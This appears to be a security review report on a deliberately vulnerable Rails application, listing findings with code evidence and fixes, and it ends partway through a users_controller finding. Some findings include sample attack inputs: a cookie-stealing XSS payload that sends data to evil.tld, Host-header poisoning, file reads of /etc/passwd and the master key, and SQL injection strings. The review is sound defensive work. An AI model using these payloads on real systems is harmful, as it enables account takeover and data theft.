
## Dockerfile

### [MEDIUM] Container process runs as root (no USER directive)
- **File**: `Dockerfile:1-9`
- **CWE**: CWE-250
- **Evidence**:
```
FROM --platform=linux/amd64 ruby:3.4.1
RUN apt-get update -qq && apt-get install -y build-essential libpq-dev nodejs
RUN mkdir /myapp
WORKDIR /myapp
ADD Gemfile /myapp/Gemfile
ADD Gemfile.lock /myapp/Gemfile.lock
RUN gem install bundler
RUN bundle install
ADD . /myapp
```
- **Explanation**: The image never switches away from the `root` user that the `ruby` base image defaults to, and there is no `USER` instruction before the application is started. Any code execution inside the container (e.g. an RCE in the Ruby app, a malicious gem's `extconf`/post-install hook, or a compromised dependency) yields root privileges inside the container, which makes container-escape and privilege-escalation attempts (kernel exploits, writable host mounts, access to Docker socket if mounted) considerably easier. A non-root user should be created and selected with `USER app` prior to the runtime entrypoint.

### [LOW] Base OS packages never receive security updates
- **File**: `Dockerfile:2`
- **CWE**: CWE-1104
- **Evidence**:
```
RUN apt-get update -qq && apt-get install -y build-essential libpq-dev nodejs
```
- **Explanation**: Only `apt-get update` is run; `apt-get upgrade` is never executed, so the Debian/Ubuntu package set shipped in the base image retains the CVEs present at build time. Since `libpq` and `nodejs` are installed and are network-facing dependencies, known vulnerabilities in those packages remain exploitable. Additionally the apt lists are left in the image (no `rm -rf /var/lib/apt/lists/*`), increasing image size and the window of stale package metadata. Use `apt-get update && apt-get upgrade -y && apt-get install -y --no-install-recommends ... && rm -rf /var/lib/apt/lists/*`.

### [LOW] Build context copied wholesale into the image
- **File**: `Dockerfile:9`
- **CWE**: CWE-538
- **Evidence**:
```
ADD . /myapp
```
- **Explanation**: `ADD .` copies the entire build context, including any files that are not excluded by a `.dockerignore` — typically `.git/` history, local `.env`/credential files, test fixtures containing keys, or CI artefacts. These secrets are then baked into the image layer and are readable by anyone who can pull the image or inspect its layers, even if later layers delete them. A restrictive `.dockerignore` (or explicit `COPY` of only the required paths) should be used.

## app/controllers/admin_controller.rb

## Security Review — `app/controllers/admin_controller.rb`

### [CRITICAL] Broken access control: administrative authorization bypass via `admin_id=1`
- **File**: `app/controllers/admin_controller.rb:3`
- **CWE**: CWE-863 (Incorrect Authorization) / CWE-284
- **Evidence**:
```ruby
before_action :administrative, if: :admin_param, except: [:get_user]
...
def admin_param
  params[:admin_id] != "1"
end
```
- **Explanation**: The `administrative` authorization filter is only executed when `admin_param` is truthy, i.e. when `params[:admin_id] != "1"`. An attacker simply appends `admin_id=1` to any request (`/admin/update_user?admin_id=1`, `/admin/delete_user?admin_id=1`, `/admin/get_all_users?admin_id=1`, `/admin/dashboard?admin_id=1`) and the entire administrative authorization check is skipped. Any authenticated (possibly unprivileged) user can therefore reach every admin-only action, including deleting other users and editing user records. The guard must be inverted — the check must run for *all* admin actions, and the super-admin identity must be derived from the session, not from a request parameter.

### [CRITICAL] Mass assignment allows privilege escalation to `admin` role
- **File**: `app/controllers/admin_controller.rb:39`
- **CWE**: CWE-915 (Improperly Controlled Modification of Dynamically-Determined Object Attributes)
- **Evidence**:
```ruby
user_params = params[:user].to_unsafe_h if params[:user].respond_to?(:to_unsafe_h)
user_params ||= params[:user]

# Filter out password fields if blank to avoid validation errors
filtered_params = user_params.reject { |k, v| (k == "password" || k == "password_confirmation") && v.blank? }

user.update(filtered_params)
user.save!
```
- **Explanation**: `params[:user]` is converted with `to_unsafe_h` (which explicitly discards the strong-parameters permit list) and passed straight to `update`. The only filtering performed is for blank password fields. An attacker who can reach this action (trivially, thanks to the `admin_id=1` bypass above, or as a legitimate admin) can submit `user[admin]=true`, `user[role]=admin`, `user[email]=attacker@evil.tld`, or any other model attribute, escalating privileges or taking over arbitrary accounts. The fix is to use `params.require(:user).permit(...)` with an explicit allow-list.

### [HIGH] Missing authorization on `get_user` enables IDOR / disclosure of arbitrary user records
- **File**: `app/controllers/admin_controller.rb:3`
- **CWE**: CWE-862 (Missing Authorization) / CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Evidence**:
```ruby
before_action :administrative, if: :admin_param, except: [:get_user]
...
def get_user
  @user = User.find_by_id(params[:admin_id].to_s)
  arr = ["true", "false"]
  @admin_select = @user.admin ? arr : arr.reverse
end
```
- **Explanation**: `get_user` is explicitly excluded from the `administrative` filter, so no role check is performed at all. Any authenticated user can request `admin/get_user?admin_id=<victim_id>` and retrieve that user's record (and whether the target is an administrator), enabling account enumeration and reconnaissance for the privilege-escalation attack above. The action must be protected by the same administrative authorization as the other actions.

### [MEDIUM] User-controlled column names and IP value passed into raw query construction (SQL injection)
- **File**: `app/controllers/admin_controller.rb:13`
- **CWE**: CWE-89 (SQL Injection)
- **Evidence**:
```ruby
def analytics
  if params[:field].nil?
    fields = "*"
  else
    fields = custom_fields.join(",")
  end

  if params[:ip]
    @analytics = Analytics.hits_by_ip(params[:ip], fields)
  else
    @analytics = Analytics.all
  end
end
...
def custom_fields
  params.require(:field).keys
end
```
- **Explanation**: The list of selected columns is built from the *keys* of the attacker-supplied `field` parameter and the IP value is taken verbatim from `params[:ip]`; both are then handed to `Analytics.hits_by_ip` as raw SQL fragments. If that method interpolates them into a `SELECT #{fields} ... WHERE ip = '#{ip}'` style statement (the typical implementation for such a helper), an attacker can inject arbitrary SQL through either the field names (`field[1]=1) FROM users-- `) or the IP value (`ip=' OR '1'='1`), allowing data exfiltration, modification, or bypass of the intended filter. The values must be validated against a whitelist of permitted columns and the IP must be parsed/normalized (e.g. `IPAddr`) and bound as a query parameter.

## app/controllers/api/v1/mobile_controller.rb

### [CRITICAL] Unsafe reflection on user-controlled `params[:class]` via `constantize`
- **File**: `app/controllers/api/v1/mobile_controller.rb:10`
- **CWE**: CWE-470 (Use of Externally-Controlled Input to Select Classes or Code)
- **Evidence**:
```ruby
def show
  if params[:class]
    model = params[:class].classify.constantize
    respond_with model.find(params[:id]).to_json
  end
end
```
- **Explanation**: `params[:class]` is fully attacker-controlled and is passed straight into `String#classify` → `String#constantize`. `constantize` resolves *any* constant reachable from the application's load path (including classes from Rails, ActiveSupport, and every gem in the bundle) and, critically, it will autoload/require the file that defines the constant. This gives an unauthenticated attacker:
  - **Arbitrary class instantiation / code execution**: passing a class whose constructor or `.find`/`.all` performs side effects (e.g. `Gem::Installer`, `Gem::Requirement`, `ERB`, `ActiveSupport::Dependencies`, `Rails::Command`, `ActionDispatch::Static`, `Kernel`, `Process`, `File`/`Dir` wrappers) can trigger file writes, command execution, or template evaluation. `constantize` alone is enough to force loading of arbitrary files in the load path.
  - **Denial of service**: naming a heavy or non-existent constant raises `NameError`/`LoadError` (500), and naming a huge relation forces a full table scan.
  - **Type confusion**: `params[:class].classify` also transforms input in surprising ways (`"user"` → `"User"`, `"admin/user"` → `"Admin::User"`, `"foo/bar"` → `"Foo::Bar"`), so the attacker can address any namespaced model.
  The identical flaw exists in `index` (line 17). The fix is to whitelist allowed model names (e.g. `PERMITTED_CLASSES = %w[User Order].freeze` and `raise unless PERMITTED_CLASSES.include?(params[:class])`) and never call `constantize` on raw input.

### [CRITICAL] Unauthenticated bulk dump of arbitrary model data (missing authentication + sensitive field exposure)
- **File**: `app/controllers/api/v1/mobile_controller.rb:3`
- **CWE**: CWE-306 (Missing Authentication for Critical Function)
- **Evidence**:
```ruby
class Api::V1::MobileController < ApplicationController
  skip_before_action :authenticated
  before_action :mobile_request?
...
def index
  if params[:class]
    model = params[:class].classify.constantize
    respond_with model.all.to_json
  else
    respond_with nil.to_json
  end
end
```
- **Explanation**: `skip_before_action :authenticated` removes all authentication, and the only remaining gate, `mobile_request?`, is trivially bypassed: it falls back to `request.user_agent =~ /ios|android/i`, so any client just sends `User-Agent: Mozilla/5.0 (iPhone)`. (It is also ineffective as a Rails filter because a `before_action` returning `false` does not halt the action chain in modern Rails.) An anonymous attacker can therefore request `?class=user` and receive `User.all.to_json` — the entire users table including `encrypted_password`, `reset_password_token`, `confirmation_token`, `remember_created_at`, PII, and any other secret column, since `to_json` on an ActiveRecord object serializes **all** attributes (no `except:` filter is applied). The same applies to `?class=admin`, `?class=session`, `?class=payment`, etc. This is a full database exfiltration primitive for any model in the schema, and it enables offline cracking of password hashes and account takeover via leaked reset tokens.

### [HIGH] Unauthenticated direct object reference / IDOR on arbitrary records
- **File**: `app/controllers/api/v1/mobile_controller.rb:11`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Evidence**:
```ruby
respond_with model.find(params[:id]).to_json
```
- **Explanation**: `model.find(params[:id])` performs a lookup by primary key with no ownership or scope check, and no authentication (see above). An attacker can iterate over IDs (`?class=user&id=1`, `2`, `3`, …) to enumerate and read every record of any model — including other users' private data, internal notes, tokens, and administrative rows — and can read records that a normal user would never be authorized to see. If the target model has a `friendly_id`/slug or a `find` overridden by a `before_find` that performs side effects, those are also triggerable. This must be replaced with an authorization-scoped query (e.g. `current_user.records.find(params[:id])`) plus an explicit policy check.

### [MEDIUM] Weak, spoofable access-control check based on `User-Agent`
- **File**: `app/controllers/api/v1/mobile_controller.rb:26`
- **CWE**: CWE-807 (Reliance on Untrusted Inputs in a Security Decision)
- **Evidence**:
```ruby
def mobile_request?
  if session[:mobile_param]
    session[:mobile_param] == "1"
  else
    request.user_agent =~ /ios|android/i
  end
end
```
- **Explanation**: The decision to expose the sensitive endpoints rests on a client-supplied `User-Agent` header that any attacker can set to `curl/8.0 (ios)`. It provides no security value whatsoever and gives a false sense of protection, since the endpoints are effectively public. Additionally, `session[:mobile_param]` is read from a session value that is itself settable through other flows (e.g. a `mobile_param=1` parameter persisted into the session), so it can be forced to `"1"` as well. This check should be removed and replaced with real authentication/authorization (API token or session) and role-based access control on the exposed models.

## app/controllers/application_controller.rb

### [HIGH] CSRF protection explicitly disabled for the entire application
- **File**: `app/controllers/application_controller.rb:9`
- **CWE**: CWE-352
- **Evidence**:
```ruby
  # Our security guy keep talking about sea-surfing, cool story bro.
  # Prevent CSRF attacks by raising an exception.
  # For APIs, you may want to use :null_session instead.
  #protect_from_forgery with: :exception
```
- **Explanation**: The only CSRF defense in the controller stack is commented out. Unless the app explicitly opts in via `config.action_controller.default_protect_from_forgery = true` (Rails ≥ 5.2 `load_defaults 5.2+`), every state-changing action in the whole application accepts cross-site forged requests. Because the app authenticates with a persistent `auth_token` cookie (`cookies[:auth_token]`) in addition to the session, an attacker can host a page with an auto-submitting form to `/users/...`, `/admin/...`, etc., and the victim's browser will execute the request with their credentials, performing privileged actions (account/profile modification, admin operations) on their behalf.

### [HIGH] Host header injection into ActionMailer URL options (password-reset link poisoning)
- **File**: `app/controllers/application_controller.rb:13-16`
- **CWE**: CWE-644 (Improper Neutralization of HTTP Headers for Scripting) / CWE-20
- **Evidence**:
```ruby
    def mailer_options
      ActionMailer::Base.default_url_options[:protocol] = request.protocol
      ActionMailer::Base.default_url_options[:host]     = request.host_with_port
    end
```
- **Explanation**: `request.host_with_port` is derived directly from the client-supplied `Host` header and is not validated against an allow-list of trusted hosts. Since this is a `before_action` running on every request (including password-reset / confirmation requests), an attacker can send a request with `Host: evil.com` and cause the generated e-mail (reset links, invitations, notifications) to contain links pointing at `http://evil.com/...`. Victims who click the legitimate-looking e-mail link are redirected to the attacker's site, leaking their reset token/session and enabling full account takeover. The same values are also written into a global (`ActionMailer::Base.default_url_options`), so a poisoned value can leak into mails generated by other threads/requests. Fix: use a fixed, configured host (e.g. `Rails.application.config.action_mailer.default_url_options`) and/or enable `config.hosts` allow-listing.

### [MEDIUM] `sanitize_font` is a no-op, exposing unsanitized CSS/HTML to views (stored XSS)
- **File**: `app/controllers/application_controller.rb:58-60`
- **CWE**: CWE-79
- **Evidence**:
```ruby
    def sanitize_font(css)
      css
    end
```
- **Explanation**: The method is exposed to the view layer via `helper_method :sanitize_font` and its name promises sanitization of user-controlled font/CSS values, but it returns the input verbatim. Any template that renders user-supplied font names or CSS through this helper (e.g. `style="<%= sanitize_font(user.font) %>"`) will emit attacker-controlled content into the page, allowing stored XSS: an attacker can break out of the `style` attribute or inject `<script>` payloads that execute in the context of every user viewing the page, enabling session/token theft and privilege escalation.

### [MEDIUM] Authentication fallback on a blank `auth_token` cookie
- **File**: `app/controllers/application_controller.rb:18-23`
- **CWE**: CWE-287 (Improper Authentication)
- **Evidence**:
```ruby
    def current_user
      @current_user ||= (
        User.find_by(auth_token: cookies[:auth_token].to_s) ||
        User.find_by(id: session[:user_id].to_s)
      )
    end
```
- **Explanation**: `cookies[:auth_token].to_s` yields `""` when the cookie is absent or empty, and the query is executed as `auth_token = ''`. If any user record can hold an empty/blank `auth_token` (e.g. accounts created before token generation, or a default `''` column value), the *first* such user is silently logged in for every anonymous visitor — a full authentication bypass into that account, including admin accounts. Additionally, the token is looked up in a plain cookie with no expiry/rotation logic, so a leaked or stale token grants indefinite access. The lookup should be skipped entirely when the cookie is blank and tokens should be rotated, scoped, and stored in a signed, `httponly`, `secure` cookie.

### [MEDIUM] Authorization check does not halt request processing when invoked inline
- **File**: `app/controllers/application_controller.rb:34-38`
- **CWE**: CWE-862 (Missing/Incorrect Authorization)
- **Evidence**:
```ruby
    def administrative
      if !is_admin?
       redirect_to root_url
     end
    end
```
- **Explanation**: `redirect_to` only halts the filter chain when used as a `before_action`; when `administrative` is called from inside an action body (or from a non-`before_action` context), the remainder of the action still executes after the redirect has been issued. The protected code path — typically the privileged mutation — therefore still runs for non-admin users, and the response is only later replaced by a `DoubleRenderError`/redirect, meaning side effects (database writes, e-mail dispatch, external calls) already occurred. The guard should `return`/`and return` or use `head :forbidden` and be enforced with `before_action :administrative` plus an explicit `return unless is_admin?` in the action.

## app/controllers/benefit_forms_controller.rb

### [CRITICAL] Unsafe reflection on user-controlled class name (`constantize`) in download action
- **File**: `app/controllers/benefit_forms_controller.rb:12`
- **CWE**: CWE-470
- **Evidence**:
```ruby
    def download
     begin
      path = params[:name]
      file = params[:type].constantize.new(path)
      send_file file, disposition: "attachment"
     rescue
      redirect_to user_benefit_forms_path(user_id: current_user.id)
     end
    end
```
- **Explanation**: `params[:type]` is fully attacker-controlled and is passed straight into `constantize`, then `.new(path)` is invoked with an attacker-controlled argument, and the resulting object is handed to `send_file`. This is arbitrary object instantiation with attacker-chosen class and argument:
  - `type=File&name=/etc/passwd` → `File.new("/etc/passwd")` returns an open `File` object; `send_file` then streams the file contents to the client (arbitrary file disclosure).
  - `type=IO&name=/etc/shadow` (or `type=Pathname&name=...`) behaves the same way.
  - `type=Tempfile`/`type=Dir`/`type=OpenSSL::X509::Certificate`/`type=Gem::Requirement`/`type=ActiveRecord::Base` and many other Ruby/Rails classes accept a single argument in `.new` and perform side effects (file creation, network access, parsing, template/command evaluation in some gems). Depending on the classes on the load path, this is escalated to remote code execution (e.g. classes that execute their argument, or `Kernel#system`/`eval` style gadgets).
  The bare `rescue` only catches `StandardError`, so it does not mitigate the issue — it merely hides failures. Any authenticated user (or unauthenticated one if the route is not guarded) can trigger it.

### [HIGH] Path traversal / arbitrary file read in download action
- **File**: `app/controllers/benefit_forms_controller.rb:11-13`
- **CWE**: CWE-22
- **Evidence**:
```ruby
      path = params[:name]
      file = params[:type].constantize.new(path)
      send_file file, disposition: "attachment"
```
- **Explanation**: `params[:name]` is used as a filesystem path with no validation, sanitization, or confinement to the intended upload directory (`Rails.root.join("public","data")`). An attacker can request `?type=File&name=/etc/passwd`, `?type=File&name=../../config/master.key`, `?type=File&name=../../.env`, or `?type=File&name=~/id_rsa` and the controller will stream those files back as an attachment. This discloses secrets such as the Rails master key, database credentials, API keys, and private keys, enabling full application compromise. There is also no authorization check that the requested file belongs to the current user, so any user can read any uploaded document of any other user.

## app/controllers/password_resets_controller.rb

### [CRITICAL] Insecure Deserialization via Marshal.load of user-controlled data
- **File**: `app/controllers/password_resets_controller.rb:6`
- **CWE**: CWE-502
- **Evidence**:
```ruby
user = Marshal.load(Base64.decode64(params[:user])) unless params[:user].nil?
```
- **Explanation**: The `params[:user]` value is fully attacker-controlled and is passed straight into `Marshal.load` with no signature, no allow-list of classes and no type check. `Marshal.load` instantiates arbitrary Ruby objects and invokes their `_load`/`marshal_load` methods, which is a well-known remote code execution primitive (e.g. gadget chains using `Gem::Requirement`, `ERB`/`Gem::Installer`, or `ActiveSupport::Duration`/`ActiveRecord` gadgets depending on the loaded gems). An attacker simply base64-encodes a crafted Marshal payload and posts it to the reset-password endpoint to execute arbitrary code on the server. Even without a full RCE gadget chain, the attacker controls the object graph, so they can construct a `User` instance with arbitrary attributes (e.g. `admin`, `role`, `password_digest`) and have it persisted by `user.save!` on line 10, giving them privilege escalation or account takeover. Fix: never deserialize user input; look the user up by id from a signed, server-side token.

### [HIGH] Password reset token is a guessable, unsalted MD5 of the email with no expiry or single-use enforcement
- **File**: `app/controllers/password_resets_controller.rb:47-62`
- **CWE**: CWE-640 / CWE-330 (weak password reset token)
- **Evidence**:
```ruby
def generate_token(id, email)
  hash = Digest::MD5.hexdigest(email)
  "#{id}-#{hash}"
end

def is_valid?(token)
  if token =~ /(?<user>\d+)-(?<email_hash>[A-Z0-9]{32})/i
    @user = User.find_by(id: $~[:user])
    email = Digest::MD5.hexdigest(@user.email)
    return true if email == $~[:email_hash]
  end
end
```
- **Explanation**: The "secret" reset token is deterministic and derived only from public/guessable data: the user id and the MD5 of the user's email address. MD5 is fast and unsalted, so an attacker who knows (or enumerates/brute-forces) a target's email can compute the valid token offline in milliseconds and then request the reset form. The token never expires, is not stored server-side, and is not invalidated after use, so it remains valid forever. Additionally, the regex is unanchored, so any string *containing* a valid `id-hash` pair is accepted. The token is also not bound to the requesting session, so a leaked/guessed token resets any account. Use a cryptographically random, expiring, single-use token stored server-side (e.g. `SecureRandom.urlsafe_base64` + `has_secure_token`).

### [HIGH] Reflected XSS via .html_safe on user-supplied email in flash message
- **File**: `app/controllers/password_resets_controller.rb:36`
- **CWE**: CWE-79
- **Evidence**:
```ruby
flash[:error] = "There was an issue sending password reset email to #{params[:email]}".html_safe unless params[:email].nil?
```
- **Explanation**: `params[:email]` is attacker-controlled and the resulting string is explicitly marked `html_safe`, which disables Rails' automatic HTML escaping when the flash is rendered in the layout. A request such as `POST /password_resets/send_forgot_password?email=<script>document.location='//evil.tld/?c='+document.cookie</script>` will have the payload echoed verbatim into the response, executing JavaScript in the victim's browser. This enables session/cookie theft, CSRF-token theft and phishing. Remove `.html_safe` (or use `ERB::Util.html_escape`).

### [MEDIUM] Unhandled nil dereference / DoS when validating a token for a nonexistent user
- **File**: `app/controllers/password_resets_controller.rb:56-57`
- **CWE**: CWE-476
- **Evidence**:
```ruby
@user = User.find_by(id: $~[:user])
email = Digest::MD5.hexdigest(@user.email)
```
- **Explanation**: `User.find_by` returns `nil` when the id does not exist, and the next line calls `@user.email` on `nil`, raising `NoMethodError` and producing a 500 error. Any anonymous user can trigger this by sending a token with an arbitrary id (e.g. `999999-` + 32 hex chars), allowing trivial error-log flooding / availability impact. Guard with `return false if @user.nil?` and use `&.` or `try`.

### [MEDIUM] Password reset performed without validating any reset token or session
- **File**: `app/controllers/password_resets_controller.rb:5-17`
- **CWE**: CWE-620 (unverified password change)
- **Evidence**:
```ruby
def reset_password
  user = Marshal.load(Base64.decode64(params[:user])) unless params[:user].nil?

  if user && params[:password] && params[:confirm_password] && params[:password] == params[:confirm_password]
    user.password = params[:password]
    user.save!
```
- **Explanation**: The action that actually changes the password never checks a reset token, a signed id, or that the current session previously passed `confirm_token`. The only "authorization" is the presence of a deserializable object in `params[:user]`. Combined with the deserialization flaw above, any unauthenticated attacker can set the password of any account (including administrator accounts) and take it over. Even after fixing the Marshal issue, the endpoint must require a valid, unexpired, single-use reset token tied to the target user.

## app/controllers/pay_controller.rb

### [HIGH] Insecure Direct Object Reference in `destroy` allows deleting any user's payment record
- **File**: `app/controllers/pay_controller.rb:29`
- **CWE**: CWE-639
- **Evidence**:
```ruby
def destroy
  pay = Pay.find_by_id(params[:id])
  if pay.present? and pay.destroy
    flash[:success] = "Successfully Deleted Entry"
  else
    flash[:error] = "Unable to process that request at this time"
  end
  redirect_to user_pay_index_path
end
```
- **Explanation**: The record is looked up solely by the client-supplied `params[:id]` with no ownership check against `current_user` (contrast with `update_dd_info`, which correctly scopes to `current_user.id`). Any authenticated user can enumerate `id` values and issue `DELETE /pay/:id` (or the mapped route) to destroy another user's direct-deposit/payment configuration, including their bank account and routing numbers. This is a horizontal privilege escalation resulting in denial of service and unauthorized modification/deletion of financial data for arbitrary users.

### [MEDIUM] Client-controlled decryption oracle exposes plaintext bank data
- **File**: `app/controllers/pay_controller.rb:38`
- **CWE**: CWE-327
- **Evidence**:
```ruby
def decrypted_bank_acct_num
  decrypted = Encryption.decrypt_sensitive_value(params[:value_to_decrypt])
  respond_to do |format|
    format.json { render json: {account_num: decrypted || "No Data" } }
  end
end
```
- **Explanation**: The endpoint accepts an arbitrary attacker-supplied ciphertext and returns its plaintext, with no ownership/authorization check on the underlying record and no integrity protection on the ciphertext. If `Encryption.decrypt_sensitive_value` uses a static key with a non-authenticated mode (e.g. AES-CBC/ECB), an attacker can use this endpoint as a decryption oracle: bit-flipping in CBC mode yields controlled plaintext modifications, and repeated queries confirm guesses about ciphertext structure. Even with an authenticated cipher, any user can decrypt any ciphertext blob they obtain (e.g. from logs, another user's serialized payload, or a leaked database dump) and retrieve full bank account numbers. Decryption should be performed server-side only for the current user's own stored record, keyed by a server-side identifier rather than by client-supplied ciphertext.

### [MEDIUM] Unvalidated financial input permits arbitrary direct-deposit percentages
- **File**: `app/controllers/pay_controller.rb:12`
- **CWE**: CWE-20
- **Evidence**:
```ruby
pay = Pay.new(
  bank_account_num: params[:bank_account_num],
  bank_routing_num: params[:bank_routing_num],
  percent_of_deposit: params[:dd_percent],
  user_id: current_user.id
)
```
- **Explanation**: `params[:dd_percent]` is written straight into the model with no numeric/range validation (no check that it is numeric, non-negative, or ≤ 100) and no model-level constraint is shown. A user can submit `dd_percent=-100`, `dd_percent=1e9`, or a non-numeric string, corrupting the percentage used to route deposits. Depending on how the downstream payout calculation handles a negative or oversized percentage, this can be used to divert or inflate the portion of a user's deposit, or to cause denial of service in payout processing. The bank account/routing fields are likewise accepted without format validation, allowing invalid or foreign accounts to be persisted for later payouts.

## app/controllers/sessions_controller.rb

### [MEDIUM] Open redirect after login via unvalidated `params[:url]`
- **File**: `app/controllers/sessions_controller.rb:12` (used at `:26`)
- **CWE**: CWE-601
- **Evidence**:
```ruby
def create
  path = params[:url].present? ? params[:url] : home_dashboard_index_path
  ...
  if user
    ...
    redirect_to path
```
- **Explanation**: The post-login destination is taken verbatim from user-supplied input and passed to `redirect_to` with no host allow-list check. An attacker crafts a link such as `https://victim-app.com/login?url=https://evil.example/login` and sends it to a victim. The victim authenticates successfully and is then bounced to the attacker's site, which can impersonate the trusted domain in a follow-up phishing page ("your session expired, please re-enter your credentials on ..."). The same parameter is echoed into the form via `@url = params[:url]` in `new`, so the malicious URL is preserved across the login round-trip. On Rails versions prior to 7.0 (where `allow_other_host` is not enabled) this is a fully exploitable open redirect; on Rails 7+ it degrades to an `UnsafeRedirectError`/500 unless `config.action_controller.raise_on_open_redirects` is disabled. Fix by validating the target against a relative-path allow-list (e.g. `path` must start with `/` and not `//`, or use `redirect_back(fallback:)` with `allow_other_host: false`).

### [MEDIUM] Permanent authentication cookie stored without `secure`/`httponly` flags and no expiry
- **File**: `app/controllers/sessions_controller.rb:22`
- **CWE**: CWE-614 (Sensitive Cookie Without 'Secure' Attribute) / CWE-1004
- **Evidence**:
```ruby
if params[:remember_me]
  cookies.permanent[:auth_token] = user.auth_token
else
  session[:user_id] = user.id
end
```
- **Explanation**: The long-lived bearer credential (`user.auth_token`) is written into a permanent cookie (≈20-year lifetime) with no explicit `secure: true`, no explicit `httponly: true`, and no `same_site`/`expires` control, and the token is never rotated or revoked on use. Consequences:
  * Without `secure: true`, the cookie is transmitted over plain HTTP, so a network attacker (open Wi-Fi, sslstrip) can passively capture the token and impersonate the user indefinitely.
  * Without an explicit `httponly: true`, the token is exposed to JavaScript, so any XSS anywhere in the app yields full account takeover via `document.cookie`.
  * `cookies.permanent` gives the token a multi-year lifetime with no server-side expiry, so a single capture (or a stale token left in a shared browser) grants long-term access; `destroy` only deletes the browser copy.
  Fix: `cookies.permanent[:auth_token] = { value: user.auth_token, secure: true, httponly: true, same_site: :lax, expires: 30.days.from_now }`, rotate the token on login/logout, and store only a hashed token server-side.

### [LOW] Unhandled exception on failed login and internal error message disclosure
- **File**: `app/controllers/sessions_controller.rb:16-28`
- **CWE**: CWE-209 (Generation of Error Message Containing Sensitive Information) / CWE-248 (Uncaught Exception)
- **Evidence**:
```ruby
begin
  user = User.authenticate(params[:email].to_s.strip.downcase, params[:password])
rescue RuntimeError => e
  # don't do ANYTHING
end

if user
  ...
else
  flash[:error] = e.message
  render "sessions/new"
end
```
- **Explanation**: Two problems in the failure path. (1) When `User.authenticate` returns `nil` normally (wrong email/password — the common case), the `rescue` block never executes, so the local `e` is `nil` and `e.message` raises `NoMethodError`, producing an unhandled 500 error instead of a graceful "invalid credentials" message; this also enables trivial error-based DoS/noise generation and, in development/staging environments, leaks a stack trace. (2) When a `RuntimeError` *is* raised, its raw message is copied into `flash[:error]` and rendered to the user, potentially disclosing internal implementation details (DB errors, SQL fragments, file paths) depending on what `User.authenticate` raises. Fix: initialize `e = nil` before the `begin` block, use a generic message such as `flash[:error] = "Invalid email or password"`, and log the underlying exception instead of surfacing it.

## app/controllers/tutorials_controller.rb

### [HIGH] ReDoS via nested quantifiers in username validation (unauthenticated)
- **File**: `app/controllers/tutorials_controller.rb:57`
- **CWE**: CWE-1333
- **Evidence**:
```ruby
username_pattern = /^(a+)+$/
...
is_valid = username =~ username_pattern
```
- **Explanation**: The pattern `/^(a+)+$/` is the canonical catastrophic-backtracking regex. The inner `a+` and the outer `(a+)+` create exponentially many ways to partition a run of `a` characters, so a request such as `GET /tutorials/redos_username?username=aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa!` forces the regex engine to explore ~2^n partitions before failing to match. Because the controller executes `skip_before_action :authenticated` (line 4), this endpoint is reachable by **any unauthenticated attacker**, and the action can be called repeatedly to saturate a Puma/Sidekiq worker. Rails' `Regexp.timeout` (1 s in Rails 8) only caps each individual match; it does not prevent an attacker from issuing many concurrent requests, each burning a full second of CPU (and holding a request slot), producing effective denial of service of the whole application. The `rescue Regexp::TimeoutError` handler proves the developers are aware the pattern hangs, yet the vulnerable pattern is still exposed on an unauthenticated route. The fix is to use a linear pattern (e.g. `/\A[a-z]+\z/`) or `URI::MailTo::EMAIL_REGEXP`-style validation, and to require authentication.

### [MEDIUM] Quadratic ReDoS in email validation regex
- **File**: `app/controllers/tutorials_controller.rb:23`
- **CWE**: CWE-1333
- **Evidence**:
```ruby
email_pattern = /^([a-zA-Z0-9_\-\.]+)@((\[[0-9]{1,3}\.[0-9]{1,3}\.[0-9]{1,3}\.)|(([a-zA-Z0-9\-]+\.)+))([a-zA-Z]{2,4}|[0-9]{1,3})(\]?)$/
...
is_valid = email =~ email_pattern
```
- **Explanation**: The domain alternative `(([a-zA-Z0-9\-]+\.)+)` contains a nested quantifier (`+` inside `+`), and the trailing `([a-zA-Z]{2,4}|[0-9]{1,3})` overlaps with the character class consumed by the domain group. A crafted address such as `a@` + `a.` repeated ~40 times + `1` forces the engine to try every possible split of the domain into `label.` groups, each with its own inner backtracking, yielding O(n^2) work per request. As with the username endpoint, this action is unauthenticated (`skip_before_action :authenticated`), so an attacker can flood it with long, malformed `email` parameters to consume server CPU and degrade availability of the whole app. The pattern should be replaced with a linear, anchored regex (or `URI::MailTo::EMAIL_REGEXP`) and the endpoint should be authenticated/rate-limited.

### [LOW] Internal exception details leaked to unauthenticated clients
- **File**: `app/controllers/tutorials_controller.rb:189`
- **CWE**: CWE-209
- **Evidence**:
```ruby
rescue => e
  render json: { error: e.message }, status: :internal_server_error
```
- **Explanation**: A blanket `rescue` returns the raw exception message in the HTTP response. Exception messages frequently contain internal details (file paths, SQL fragments, gem versions, class names). Since the controller skips authentication, any anonymous client can trigger and read these messages, aiding reconnaissance for further attacks. The message should be logged server-side and replaced with a generic error string in the response.

## app/controllers/users_controller.rb

### [CRITICAL] SQL Injection via string interpolation in user lookup
- **File**: `app/controllers/users_controller.rb:29`
- **CWE**: CWE-89
- **Evidence**:
```ruby
user = User.where("id = '#{params[:user][:id]}'")[0]
```
- **Explanation**: The `id` value taken directly from the request body is interpolated into a raw SQL string instead of being passed as a bound parameter. An attacker submits a crafted `user[id]` value such as `' OR '1'='1` or `1' UNION SELECT ...--` to break out of the quoted literal and inject arbitrary SQL. This allows reading arbitrary database contents (e.g. password hashes, session data), modifying/deleting rows, and in some configurations escalating to OS command execution via database-specific functions. It must be replaced with `User.find_by(id: params[:user][:id])` or `User.where(id: params[:user][:id])`.

### [HIGH] Mass assignment (`permit!`) allows privilege escalation at signup
- **File**: `app/controllers/users_controller.rb:50`
- **CWE**: CWE-915
- **Evidence**:
```ruby
def user_params
  params.require(:user).permit!
end
```
- **Explanation**: `permit!` whitelists every attribute in the `user` parameter hash, including sensitive model attributes such as `admin`, `role`, `confirmed`, `password_digest`, or `id`. Since `create` is reachable without authentication (`skip_before_action :authenticated, only: [:new, :create]`), an anonymous attacker can POST `user[admin]=true` (or `user[role]=admin`) to `/signup` and register an account with administrative privileges, taking full control of the application. Strong parameters must explicitly whitelist only the intended attributes (`email`, `password`, `password_confirmation`, `first_name`, `last_name`).

### [HIGH] Broken access control / IDOR in account update
- **File**: `app/controllers/users_controller.rb:29`
- **CWE**: CWE-639
- **Evidence**:
```ruby
user = User.where("id = '#{params[:user][:id]}'")[0]

if user
  user.update(user_params_without_password)
```
